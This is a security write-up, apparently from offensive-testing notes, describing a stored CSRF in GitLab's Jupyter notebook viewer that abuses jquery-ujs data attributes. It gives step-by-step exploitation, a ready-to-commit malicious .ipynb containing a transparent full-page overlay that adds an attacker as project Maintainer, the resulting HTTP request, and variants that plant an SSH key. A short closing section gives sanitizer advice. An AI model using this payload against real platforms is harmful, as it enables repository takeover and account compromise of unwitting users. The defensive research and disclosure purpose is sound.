# Stored CSRF via Jupyter Notebook HTML and jquery-ujs Data Attribute Gadget (GitLab)

**P2 — repository takeover impact.**

## Overview

GitLab Jupyter notebook viewer renders Markdown cells as raw HTML without sanitizing `data-*` attributes. `jquery-ujs` (Rails apps) listens for `data-remote`, `data-method`, `data-params` on anchor elements and fires authenticated AJAX requests. Attacker commits malicious `.ipynb` with transparent full-page overlay → privileged API request on any authenticated click.

## Indicators

- Platform renders Jupyter `.ipynb` Markdown cells as HTML
- `jquery-ujs` or `rails-ujs` loaded on viewer page
- `data-*` attributes on `<a>` elements preserved — not stripped
- API endpoints exposing state-changing actions accepting PUT/POST with session cookies

## Exploitation

1. Confirm `jquery-ujs`/`rails-ujs` loaded — verify `data-remote="true"` fires XHR.
2. Test `data-*` survival: commit test `.ipynb` with `<a data-remote="true" data-method="get" data-url="/api/v4/user">test</a>`.
3. Identify target API: `PUT /api/v4/projects/<PROJECT_ID>/members` (add Maintainer).
4. Craft malicious notebook: transparent `<a>` covering entire viewport.
5. Commit, send victim link. Any click triggers AJAX with victim's session.

## Triggered AJAX Request

```http
PUT /api/v4/projects/PROJECT_ID/members HTTP/1.1
Host: target.example.com
X-Requested-With: XMLHttpRequest
Cookie: _gitlab_session=<victim_session>

user_id=ATTACKER_ID&access_level=40
# access_level=40 = Maintainer
```

## Malicious Notebook JSON

```json
{
  "cells": [{
    "cell_type": "markdown",
    "source": [
      "<a data-method=\"put\" data-params=\"user_id=ATTACKER_ID&access_level=40\" data-remote=\"true\" data-url=\"/api/v4/projects/PROJECT_ID/members\" style=\"background-color: rgba(0, 0, 0, 0); border: 0; cursor: default; height: 100%; left: 0; position: absolute; top: 0; width: 100%; z-index: 1000\" />"
    ]
  }],
  "metadata": {"kernelspec": {"name": "python3", "display_name": "Python 3", "language": "python"}},
  "nbformat": 4, "nbformat_minor": 2
}
```

| Attribute | Purpose |
|---|---|
| `data-remote="true"` | jquery-ujs fires async XHR |
| `data-method="put"` | Override GET to PUT |
| `data-params="..."` | Request body |
| `data-url="..."` | Target endpoint |
| `style="position:absolute; width:100%; height:100%..."` | Full-page overlay |

## Other API Actions

- Status: `data-method="put"` → `/api/v4/user/status` with `message=ATTACKER_CONTROLLED`
- SSH key: `data-method="post"` → `/api/v4/user/keys` with attacker's public key

## Key Takeaways

- `jquery-ujs`, `rails-ujs`, `htmx` = CSRF gadgets when user-controlled HTML rendered without sanitizing `data-*`.
- HTML sanitizers must explicitly strip `data-remote`, `data-method`, `data-params`, `data-url` — default allowlists pass them through.
- Full-page overlay requires single click anywhere.
- Extends to any platform: render user HTML + load jquery-ujs + expose state-changing API = potentially vulnerable.
